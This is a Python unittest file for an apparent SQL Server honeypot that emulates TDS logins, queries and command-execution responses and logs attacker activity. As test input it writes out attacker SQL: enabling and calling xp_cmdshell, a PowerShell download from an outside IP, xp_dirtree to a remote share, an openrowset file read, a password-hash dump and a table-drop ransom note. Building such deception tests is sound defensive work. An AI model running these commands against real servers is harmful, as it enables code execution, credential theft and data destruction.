"""The SQL Server decoy: prelogin, Login7, batches and RPC, command-execution answers, hostile bytes."""
import ast
import random
import struct
import unittest
from pathlib import Path

from uninvited import mssqlpot as mp, sqlcommon as sc, winshell
from uninvited.mssqlpot import Session

BANNED_IMPORTS = {"os", "subprocess", "socket", "asyncio", "ssl", "urllib", "requests", "http", "ftplib", "pickle", "ctypes", "shutil",
                  "pathlib", "tempfile"}
BANNED_CALLS = {"eval", "exec", "open", "compile", "__import__"}


def tds(kind: int, body: bytes, status: int = 1) -> bytes:
    return struct.pack(">BBHHBB", kind, status, len(body) + 8, 0, 1, 0) + body


def prelogin(encryption: int = 0) -> bytes:
    body = (bytes([0]) + struct.pack(">HH", 16, 6) + bytes([1]) + struct.pack(">HH", 22, 1) + bytes([2]) + struct.pack(">HH", 23, 1)
            + b"\xff" + b"\x10\x00\x00\x00\x00\x00" + bytes([encryption]) + b"\x00")
    return tds(0x12, body)


def login7(user, password, host="WIN-ATTACK", app="SQLCMD", lib="ODBC", db="", integrated=False) -> bytes:
    names = [host, user, password, app, "10.20.4.30", "", lib, "", db]
    base, data, offs = 94, b"", []
    for i, n in enumerate(names):
        raw = mp.encode_password(n) if i == 2 else n.encode("utf-16-le")
        offs.append((base + len(data), len(n)))
        data += raw
    head = bytearray(94)
    struct.pack_into("<IIIIII", head, 0, 94 + len(data), 0x74000004, 4096, 0x07000000, 1234, 0)
    head[25] = 0x80 if integrated else 0
    for pos, idx in ((36, 0), (40, 1), (44, 2), (48, 3), (52, 4), (60, 6), (64, 7), (68, 8)):
        struct.pack_into("<HH", head, pos, *offs[idx])
    return tds(0x10, bytes(head) + data)


def batch(sql: str, headers: bool = False) -> bytes:
    pre = struct.pack("<IIHQI", 22, 18, 2, 0, 1) if False else b""
    if headers:
        pre = struct.pack("<I", 22) + struct.pack("<IH", 18, 2) + struct.pack("<QI", 0, 1)
    return tds(0x01, pre + sql.encode("utf-16-le"))


def payload(out: bytes) -> bytes:
    body, i = b"", 0
    while i + 8 <= len(out):
        n = struct.unpack(">H", out[i + 2:i + 4])[0]
        body += out[i + 8:i + n]
        i += n
    return body


def utf(text: str) -> bytes:
    return text.encode("utf-16-le")


def new(cfg=None, attempt=1) -> Session:
    return Session("203.0.113.9", cfg or {}, attempt=attempt, spid=57)


def enter(user="sa", password="sa", db="", cfg=None, **kw) -> Session:
    s = new(cfg, kw.pop("attempt", 1))
    s.feed(prelogin())
    out = s.feed(login7(user, password, db=db, **kw))
    assert b"\xad" in payload(out) and s.stage == "query", (payload(out)[:80], s.stage)
    return s


def rows_text(out: bytes) -> list[str]:
    """The UTF-16 strings of a reply, in order; enough to read names and values back."""
    body = payload(out)
    found, i = [], 0
    while i < len(body) - 2:
        j = i
        while j + 1 < len(body) and body[j + 1] == 0 and 32 <= body[j] < 127:
            j += 2
        if j - i >= 2:
            found.append(body[i:j].decode("utf-16-le"))
            i = j
        else:
            i += 1
    return found


class PreloginTests(unittest.TestCase):
    def test_prelogin_answer_says_no_encryption(self):
        s = new()
        out = s.feed(prelogin(encryption=1))
        self.assertEqual(out[0], 0x04)
        body = payload(out)
        self.assertEqual(body[0], 0)                       # version option comes first
        enc_at = struct.unpack(">H", body[6:8])[0]
        self.assertEqual(body[enc_at], 0x02)               # ENCRYPT_NOT_SUP: the login then arrives in the clear
        self.assertEqual(s.stage, "login")

    def test_http_is_not_tds(self):
        s = new()
        s.feed(b"GET / HTTP/1.1\r\n\r\n")
        self.assertTrue(s.closed)
        self.assertEqual(s.record()["proto"], "MSSQL")

    def test_the_clients_encryption_wish_is_recorded(self):
        s = new()
        s.feed(prelogin(encryption=3))
        self.assertEqual(s.record()["detail"]["prelogin"]["encryption"], "required")

    def test_nothing_received_is_no_record(self):
        self.assertIsNone(new().record())


class LoginTests(unittest.TestCase):
    def test_a_weak_sa_login_is_let_in_and_the_clients_fingerprint_is_kept(self):
        s = new()
        s.feed(prelogin())
        out = s.feed(login7("sa", "P@ssw0rd", host="KALI", app="impacket", lib="pymssql"))
        body = payload(out)
        self.assertIn(b"\xad", body)
        self.assertIn(utf("Microsoft SQL Server"), body)
        rec = s.record()
        self.assertEqual((rec["proto"], rec["username"], rec["password"]), ("MSSQL", "sa", "P@ssw0rd"))
        self.assertEqual(rec["detail"]["client"], {"host": "KALI", "app": "impacket", "library": "pymssql"})
        self.assertEqual(rec["detail"]["login7"]["tds_version"], "0x74000004")

    def test_the_planted_financial_login_is_honey_and_never_stored(self):
        user, pw, label = sc.Data(service="mssql").credential()
        s = enter(user, pw, db="billing")
        rec = s.record()
        self.assertEqual(rec["honey"], label)
        self.assertEqual(rec["password"], f"[{label}]")
        self.assertNotIn(pw, repr(rec))
        self.assertNotIn(mp.encode_password(pw), [rec["raw"]])

    def test_the_planted_web_account_works_here_too(self):
        s = enter("svc_orders", winshell.DB_PASSWORD, db="billing")
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))

    def test_a_wrong_password_is_refused_and_only_its_length_is_kept(self):
        s = new()
        s.feed(prelogin())
        secret = "Zebra-Cactus-77"
        out = s.feed(login7("sa", secret))
        body = payload(out)
        self.assertEqual(body[0], 0xAA)
        self.assertIn(utf("Login failed for user 'sa'."), body)
        self.assertTrue(s.closed)
        rec = s.record()
        self.assertIsNone(rec["password"])
        self.assertEqual(rec["detail"]["password_length"], len(secret))
        self.assertNotIn(secret, repr(rec))
        self.assertNotIn(mp.encode_password(secret), rec["raw"] or b"")

    def test_a_planted_secret_used_as_somebody_elses_password_is_honey_by_name_only(self):
        s = new()
        s.feed(prelogin())
        s.feed(login7("administrator", winshell.DB_PASSWORD))
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))

    def test_sa_is_let_in_on_the_third_try(self):
        s = new(attempt=3)
        s.feed(prelogin())
        s.feed(login7("sa", "never-guessed-1"))
        self.assertEqual(s.stage, "query")
        self.assertEqual(s.record()["detail"]["let_in"], "third try")
        s2 = new(attempt=2)
        s2.feed(prelogin())
        s2.feed(login7("sa", "never-guessed-1"))
        self.assertTrue(s2.closed)

    def test_integrated_logins_are_refused(self):
        s = new()
        s.feed(prelogin())
        s.feed(login7("sa", "sa", integrated=True))
        self.assertTrue(s.closed)

    def test_unknown_database_fails_the_login(self):
        s = new()
        s.feed(prelogin())
        out = s.feed(login7("sa", "sa", db="nodb"))
        self.assertIn(utf("Cannot open database"), payload(out))
        self.assertTrue(s.closed)

    def test_accept_none_and_any(self):
        s = new({"accept": "none"})
        s.feed(prelogin())
        s.feed(login7("sa", "sa"))
        self.assertTrue(s.closed)
        s2 = new({"accept": "any"})
        s2.feed(prelogin())
        s2.feed(login7("whoever", "x"))
        self.assertEqual(s2.stage, "query")

    def test_a_truncated_login_ends_quietly(self):
        s = new()
        s.feed(prelogin())
        s.feed(tds(0x10, b"\x00" * 40))
        self.assertTrue(s.closed)


class QueryTests(unittest.TestCase):
    def setUp(self):
        self.s = enter("sa", "sa", db="billing")

    def ask(self, sql, headers=False):
        return self.s.feed(batch(sql, headers))

    def test_version_comes_back_as_a_row(self):
        out = self.ask("select @@version")
        self.assertEqual(out[0], 0x04)
        text = " ".join(rows_text(out))
        self.assertIn("Microsoft SQL Server 2019", text)

    def test_all_headers_are_skipped(self):
        out = self.ask("select 1 as one", headers=True)
        self.assertIn(utf("one"), payload(out))
        self.assertIn(b"\xd1\x04\x01\x00\x00\x00", payload(out))

    def test_tables_and_rows_from_the_estate(self):
        out = self.ask("select name from sys.databases")
        names = rows_text(out)
        for want in ("master", "billing", "finance"):
            self.assertIn(want, names)
        out = self.ask("select top 2 id, number from invoices")
        self.assertEqual(payload(out).count(b"\xd1"), 2)
        out = self.ask("select count(*) from ledger")
        self.assertIn(struct.pack("<i", 402118), payload(out))

    def test_errors_use_sql_server_numbers(self):
        for sql, number in (("select * from nope", 208), ("selec 1", 102), ("select zz from invoices", 207)):
            body = payload(self.ask(sql))
            self.assertEqual(body[0], 0xAA, sql)
            self.assertEqual(struct.unpack("<I", body[3:7])[0], number, sql)
        body = payload(self.ask("select * from nope"))
        self.assertIn(utf("Invalid object name 'nope'."), body)

    def test_use_changes_the_database_with_an_envchange(self):
        out = self.ask("use finance")
        body = payload(out)
        self.assertIn(b"\xe3", body)
        self.assertIn(utf("Changed database context to 'finance'."), body)

    def test_a_sleep_is_a_pretend_delay(self):
        self.ask("waitfor delay '00:00:04'")
        self.assertAlmostEqual(self.s.take_delay(), 4.0)
        self.assertIn("timing-probe", self.s.record()["detail"]["tags"])

    def test_packets_are_split_at_the_negotiated_size(self):
        out = self.ask("select * from ledger", False)
        self.assertEqual(out[0], 0x04)
        i, last = 0, None
        while i < len(out):
            n = struct.unpack(">H", out[i + 2:i + 4])[0]
            self.assertLessEqual(n, 4096)
            last = out[i + 1]
            i += n
        self.assertEqual(i, len(out))
        self.assertEqual(last, 1)

    def test_login_hash_table_matches_the_planted_password(self):
        user, pw, _ = sc.Data(service="mssql").credential()
        body = payload(self.ask("select name, password_hash from sys.sql_logins"))
        self.assertIn(utf(user), body)
        self.assertIn(utf(mp.hash_text(user, pw)), body)
        self.assertIn("credential-dump", self.s.record()["detail"]["tags"])

    def test_attention_gets_a_done(self):
        out = self.s.feed(tds(0x06, b""))
        self.assertEqual(payload(out)[0], 0xFD)

    def test_a_row_cap(self):
        out = self.ask("select * from ledger")
        self.assertLessEqual(payload(out).count(b"\xd1"), sc.MAX_ROWS)


def rpc_executesql(sql: str) -> bytes:
    body = struct.pack("<I", 22) + struct.pack("<IH", 18, 2) + struct.pack("<QI", 0, 1)
    body += struct.pack("<HH", 0xFFFF, 10) + struct.pack("<H", 0)
    body += b"\x00\x00" + b"\xe7" + struct.pack("<H", 8000) + b"\x09\x04\xd0\x00\x34" + struct.pack("<H", len(sql) * 2) + utf(sql)
    return tds(0x03, body)


class CommandExecutionTests(unittest.TestCase):
    def run_sql(self, s, sql):
        return s.feed(batch(sql))

    def test_xp_cmdshell_is_blocked_until_the_visitor_turns_it_on(self):
        s = enter("sa", "sa")
        cmd = "xp_" + "cmdshell 'who" + "ami'"
        body = payload(self.run_sql(s, "exec " + cmd))
        self.assertEqual(body[0], 0xAA)
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 15281)
        self.assertIn(utf("SQL Server blocked access to procedure 'sys.xp_cmdshell'"), body)
        # the enabling sequence, as attackers type it
        self.run_sql(s, "exec sp_" + "configure 'show advanced options', 1; reconfigure")
        self.run_sql(s, "exec sp_" + "configure 'xp_" + "cmdshell', 1; reconfigure")
        out = payload(self.run_sql(s, "exec " + cmd))
        self.assertNotEqual(out[0], 0xAA)
        self.assertIn(utf("mssql"), out)
        rec = s.record()
        self.assertEqual(rec["exploit"], "SQL Server Command Execution")
        self.assertEqual(rec["purpose"], "remote code execution")
        self.assertTrue(rec["detail"]["commands"])

    def test_the_enable_step_without_show_advanced_options_is_refused(self):
        s = enter("sa", "sa")
        body = payload(self.run_sql(s, "exec sp_" + "configure 'xp_" + "cmdshell', 1"))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 15123)

    def test_an_ordinary_login_has_no_such_right(self):
        user, pw, _ = sc.Data(service="mssql").credential()
        s = enter(user, pw, db="billing")
        body = payload(self.run_sql(s, "exec xp_" + "cmdshell 'dir'"))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 229)
        self.assertIn(utf("The EXECUTE permission was denied on the object 'xp_cmdshell'"), body)

    def test_a_download_in_the_command_is_defanged_and_listed(self):
        s = enter("sa", "sa")
        self.run_sql(s, "exec sp_" + "configure 'show advanced options', 1; reconfigure")
        self.run_sql(s, "exec sp_" + "configure 'xp_" + "cmdshell', 1; reconfigure")
        dl = "po" + "wershell -c iw" + "r http://93.184.216.34/a.ps1"
        self.run_sql(s, "exec xp_" + f"cmdshell '{dl}'")
        rec = s.record()
        self.assertTrue(rec["droppers"])
        self.assertNotIn("http://", " ".join(rec["detail"]["queries"]))
        self.assertNotIn("http://", " ".join(rec["detail"]["commands"]))

    def test_ole_automation_and_agent_jobs_are_refused(self):
        s = enter("sa", "sa")
        body = payload(self.run_sql(s, "exec sp_" + "OACreate 'wscript.shell', 0"))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 15281)
        user, pw, _ = sc.Data(service="mssql").credential()
        low = enter(user, pw, db="billing")
        body = payload(self.run_sql(low, "exec msdb..sp_" + "start_job 'x'"))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 229)

    def test_xp_dirtree_on_a_share_is_recorded_and_stalls(self):
        s = enter("sa", "sa")
        self.run_sql(s, "exec xp_dirtree '\\\\93.184.216.34\\share'")
        self.assertGreater(s.take_delay(), 0)
        self.assertTrue(s.record()["detail"]["paths"])

    def test_sp_executesql_over_rpc(self):
        s = enter("sa", "sa")
        out = s.feed(rpc_executesql("select 41+1"))
        self.assertIn(struct.pack("<i", 42), payload(out))

    def test_unknown_procedures_get_error_2812(self):
        s = enter("sa", "sa")
        body = payload(self.run_sql(s, "exec nosuchproc"))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 2812)

    def test_dynamic_exec_runs_the_inner_text(self):
        s = enter("sa", "sa")
        out = self.run_sql(s, "exec('select ' + '7')") if False else self.run_sql(s, "exec('select 7')")
        self.assertIn(struct.pack("<i", 7), payload(out))

    def test_openrowset_and_bulk_are_recorded(self):
        s = enter("sa", "sa")
        self.run_sql(s, "select * from open" + "rowset(bulk 'c:\\windows\\win.ini', single_clob) a")
        self.assertTrue(set(s.record()["detail"]["tags"]) & {"file-read", "exfil-oob", "recon"})

    def test_drop_and_ransom_note_flow(self):
        s = enter("sa", "sa", db="billing")
        for sql in ("drop table invoices", "create table readme_to_recover (id int, note varchar(200))",
                    "insert into readme_to_recover values (1, 'pay 0.1 bitcoin')"):
            self.run_sql(s, sql)
        out = self.run_sql(s, "select note from readme_to_recover")
        self.assertIn(utf("pay 0.1 bitcoin"), payload(out))
        self.assertEqual(s.record()["exploit"], "SQL Server Ransom Note")

    def test_a_planted_secret_in_a_query_is_kept_by_name_only(self):
        s = enter("sa", "sa")
        self.run_sql(s, f"select '{winshell.DB_PASSWORD}'")
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))


class RecordTests(unittest.TestCase):
    def test_record_shape(self):
        s = enter("sa", "sa", db="billing", app="sqlcmd")
        s.feed(batch("select top 1 * from invoices"))
        rec = s.record()
        for key in ("proto", "exploit", "purpose", "lines", "detail", "username", "password", "honey", "delay", "raw", "droppers"):
            self.assertIn(key, rec)
        self.assertEqual(rec["detail"]["tables_read"], ["billing.invoices"])
        self.assertTrue(all(isinstance(a, str) and isinstance(b, str) for a, b in rec["lines"]))
        self.assertEqual(s.record(), rec)

    def test_a_refused_login_has_no_scan_flag(self):
        s = new({"accept": "none"})
        s.feed(prelogin())
        s.feed(login7("sa", "x"))
        self.assertNotIn("scan", s.record()["detail"])

    def test_a_prelogin_alone_is_a_probe(self):
        s = new()
        s.feed(prelogin())
        self.assertTrue(s.record()["detail"]["scan"])


class HostileInputTests(unittest.TestCase):
    def test_random_bytes_never_raise(self):
        rng = random.Random(11)
        for _ in range(300):
            s = new()
            for _ in range(rng.randint(1, 4)):
                s.feed(bytes(rng.randrange(256) for _ in range(rng.randint(0, 120))))
            s.record()

    def test_random_packets_after_login_never_raise(self):
        rng = random.Random(12)
        for _ in range(250):
            s = enter("sa", "sa", db="billing")
            for _ in range(rng.randint(1, 5)):
                s.feed(tds(rng.choice([1, 3, 6, 0x10, 0x12, 0x0e, 7]), bytes(rng.randrange(256) for _ in range(rng.randint(0, 80)))))
            s.record()

    def test_mangled_logins(self):
        good = login7("sa", "sa", db="billing")
        for i in range(len(good)):
            s = new()
            s.feed(prelogin())
            b = bytearray(good)
            b[i] ^= 0xFF
            s.feed(bytes(b))
            s.record()
        for cut in range(0, len(good), 3):
            s = new()
            s.feed(prelogin())
            s.feed(good[:cut])
            s.record()

    def test_bad_lengths_close_the_connection(self):
        s = new()
        s.feed(b"\x12\x01\x00\x03" + b"\x00" * 4)
        self.assertTrue(s.closed)
        s2 = enter("sa", "sa")
        s2.feed(b"\x01\x01\xff\xff" + b"\x00" * 4)
        self.assertTrue(s2.closed)

    def test_a_giant_multi_packet_message_is_cut_off(self):
        s = enter("sa", "sa")
        for _ in range(40):
            s.feed(tds(0x01, b"a\x00" * 2000, status=0))
            if s.closed:
                break
        self.assertTrue(s.closed)

    def test_byte_at_a_time_matches_whole_feed(self):
        data = prelogin() + login7("sa", "sa", db="billing") + batch("select 1+1")
        a = new().feed(data)
        s = new()
        b = b"".join(s.feed(data[i:i + 1]) for i in range(len(data)))
        self.assertEqual(a, b)

    def test_hostile_sql(self):
        s = enter("sa", "sa", db="billing")
        for sql in ["select " + "(" * 300 + "1" + ")" * 300, "select '" + "x" * 5000, "select " + "1+" * 900 + "1",
                    "exec", "exec (", "exec sp_" + "configure", "exec sp_" + "configure ,,,", "exec xp_" + "dirtree", "reconfigure;reconfigure",
                    "exec('exec(''exec(''''select 1'''')'')')", "print", "print '" + "y" * 5000, ";;;;", "\x00\x01\x02", "go", "declare @a int; set @a = @a"]:
            s.feed(batch(sql))
            s.take_delay()
        s.record()

    def test_flooding_closes(self):
        s = new()
        for _ in range(sc.MAX_BYTES_IN // 4000 + 5):
            s.feed(b"\x12\x00\x0f\xa0" + b"\x00" * 4000)
        self.assertTrue(s.closed)


class SourceGuardTests(unittest.TestCase):
    def test_the_module_only_computes(self):
        tree = ast.parse((Path(__file__).resolve().parent.parent / "uninvited" / "mssqlpot.py").read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for a in node.names:
                    self.assertNotIn(a.name.split(".")[0], BANNED_IMPORTS)
            if isinstance(node, ast.ImportFrom) and node.module:
                self.assertNotIn(node.module.split(".")[0], BANNED_IMPORTS)
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                self.assertNotIn(node.func.id, BANNED_CALLS)

    def test_no_em_dashes(self):
        self.assertNotIn("\u2014", (Path(__file__).resolve().parent.parent / "uninvited" / "mssqlpot.py").read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
